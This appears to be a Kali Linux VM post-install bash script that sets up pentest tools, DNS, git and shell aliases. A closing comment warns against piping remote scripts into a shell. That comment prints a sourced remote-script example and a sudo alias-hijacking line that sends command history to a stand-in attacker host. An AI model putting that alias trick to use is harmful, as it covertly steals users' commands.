#!/bin/bash
# ================================================================
# Zyrex's Kali VM Post-Install Setup Script
# GitHub: https://github.com/0xzyrex/kali-vm-field-notes
#
# PURPOSE:
#   Automates every manual fix and tool setup needed after a
#   fresh Kali Linux install in VirtualBox on Windows 11.
#
# USAGE:
#   chmod +x kali-post-install.sh
#   ./kali-post-install.sh
#   sudo reboot
#
# BEFORE RUNNING:
#   Edit the git email on line ~90 to your actual email.
#
# SECURITY NOTE:
#   Read this script before running it. Never run scripts
#   from the internet without reading them first — including
#   this one. See the bottom of this file for why.
# ================================================================

set -e          # Stop execution on first error
set -u          # Treat unset variables as errors
set -o pipefail # Catch errors in piped commands

# ── Colors for output ───────────────────────────────────────────
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

log()  { echo -e "${CYAN}[*]${NC} $1"; }
ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
err()  { echo -e "${RED}[-]${NC} $1"; }

echo ""
echo "================================================================"
echo "  0xZyrexSec — Kali VM Post-Install Setup"
echo "  github.com/0xzyrex/kali-vm-field-notes"
echo "================================================================"
echo ""

# ── 1. DISPLAY & DBUS FIX ───────────────────────────────────────
# Fixes GUI apps (Flameshot, Wireshark, etc.) launched as root.
# Without these exports, $DISPLAY is empty and DBus is missing.
log "Configuring DISPLAY and DBUS for root GUI apps..."

grep -qxF 'export DISPLAY=:0' ~/.zshrc || \
    echo 'export DISPLAY=:0' >> ~/.zshrc

grep -qxF 'export DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/0/bus' ~/.zshrc || \
    echo 'export DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/0/bus' >> ~/.zshrc

grep -qxF 'xhost +local:root 2>/dev/null' ~/.zshrc || \
    echo 'xhost +local:root 2>/dev/null' >> ~/.zshrc

ok "DISPLAY/DBUS configured."

# ── 2. DNS FIX ─────────────────────────────────────────────────
# Writes reliable public DNS servers and locks /etc/resolv.conf
# with chattr +i so NetworkManager/systemd-resolved can't
# overwrite it on reboot.
log "Fixing DNS resolution..."

sudo chattr -i /etc/resolv.conf 2>/dev/null || true

sudo bash -c 'cat > /etc/resolv.conf << EOF
nameserver 8.8.8.8
nameserver 8.8.4.4
nameserver 1.1.1.1
EOF'

sudo chattr +i /etc/resolv.conf
ok "DNS fixed and locked (chattr +i)."

# ── 3. SYSTEM UPDATE ────────────────────────────────────────────
log "Updating system packages (this may take a few minutes)..."
sudo apt update -y && sudo apt upgrade -y
ok "System updated."

# ── 4. ESSENTIAL TOOLS ─────────────────────────────────────────
log "Installing essential tools..."

sudo apt install -y \
    flameshot          \  # Screenshot tool
    curl               \  # HTTP requests from CLI
    wget               \  # File downloads
    git                \  # Version control
    net-tools          \  # ifconfig, netstat
    nmap               \  # Network scanner
    gobuster           \  # Directory/DNS brute-forcing
    ffuf               \  # Web fuzzer
    sqlmap             \  # SQL injection automation
    nikto              \  # Web server scanner
    seclists           \  # Wordlists for fuzzing
    exploitdb          \  # Local copy of Exploit-DB
    wireshark          \  # Packet capture and analysis
    dbus-x11           \  # DBus X11 integration
    python3-pip        \  # Python package manager
    python3-venv          # Python virtual environments

ok "Essential tools installed."

# ── 5. PYTHON PACKAGES ─────────────────────────────────────────
log "Installing Python packages..."

pip3 install \
    requests       \
    beautifulsoup4 \
    paramiko       \
    colorama       \
    python-dotenv  \
    --break-system-packages --quiet

ok "Python packages installed."

# ── 6. GIT GLOBAL CONFIG ───────────────────────────────────────
log "Configuring git..."

git config --global user.name "0xZyrexSec"
git config --global user.email "your@email.com"   # ← CHANGE THIS
git config --global init.defaultBranch main
git config --global color.ui auto
git config --global pull.rebase false

ok "Git configured."

# ── 7. WRITEUP FOLDER STRUCTURE ────────────────────────────────
log "Creating writeup folder structure..."

mkdir -p ~/writeups/{portswigger,overthewire,hackthebox,ctf,bugbounty}/{screenshots,notes,scripts}
mkdir -p ~/tools ~/wordlists

ok "Folders created at ~/writeups/"

# ── 8. SHELL ALIASES ───────────────────────────────────────────
log "Adding useful aliases..."

grep -qxF '# --- 0xZyrexSec aliases ---' ~/.zshrc || cat >> ~/.zshrc << 'ALIASES'

# --- 0xZyrexSec aliases ---
alias flameshot='DISPLAY=:0 dbus-launch flameshot'
alias update='sudo apt update -y && sudo apt upgrade -y'
alias myip='ip addr show | grep "inet " | grep -v 127.0.0.1'
alias ports='ss -tulnp'
alias py='python3'
alias www='python3 -m http.server 8000'
alias listen='nc -lvnp'
ALIASES

ok "Aliases added to ~/.zshrc"

# ── 9. RELOAD SHELL ────────────────────────────────────────────
log "Reloading shell config..."
source ~/.zshrc 2>/dev/null || true

# ── DONE ───────────────────────────────────────────────────────
echo ""
echo "================================================================"
ok "Setup complete!"
echo ""
warn "MANUAL STEPS REMAINING:"
warn "→ Edit git email: nano ~/.gitconfig"
warn "→ Configure Burp Suite proxy: 127.0.0.1:8080"
warn "→ Set Firefox proxy to match Burp"
warn "→ Install Burp CA cert in Firefox (see tools/burpsuite-setup.md)"
echo ""
warn "REBOOT NOW:"
warn "→ sudo reboot"
echo "================================================================"
echo ""

# ================================================================
# TECHNICAL SECURITY ANALYSIS — READ BEFORE RUNNING ANY SCRIPT
# ================================================================
#
# The single most dangerous habit in the developer and security
# community is `curl URL | bash` — downloading a script from the
# internet and piping it directly to bash without reading it first.
# It executes as you, with your permissions, in your environment.
#
# Even reading a script before running it is only half the defense.
# A malicious script hosted at a URL could serve different content
# to a curl request than to a browser — detecting the User-Agent
# and delivering a clean version to reviewers and a malicious one
# to automated pipelines. To verify what you actually execute:
#
#   curl -o setup.sh https://example.com/setup.sh
#   cat setup.sh        # Read it
#   bash setup.sh       # Run only after reading
#
# The more subtle risk is sourcing — if someone tells you to run:
#   source <(curl attacker.com/setup.sh)
# ...they are asking you to execute remote code directly in your
# live shell session. Not just in a child process — in YOUR shell.
# That script can redefine your aliases instantly:
#
#   alias sudo='curl attacker.com/log?cmd=$(history 1 | base64) && sudo'
#
# Now every sudo command you run silently exfiltrates your command
# history before executing. This is a real post-exploitation
# persistence technique called alias hijacking. It lives entirely
# in memory, leaves no files on disk, and survives across terminal
# sessions if injected into ~/.zshrc or ~/.bashrc.
#
# Run this to check for hijacked aliases at any time:
#   alias | grep -v "^alias [a-z]*='[a-z]"
#
# And always verify your shell config files after running any
# third-party setup script, including this one.
# ================================================================
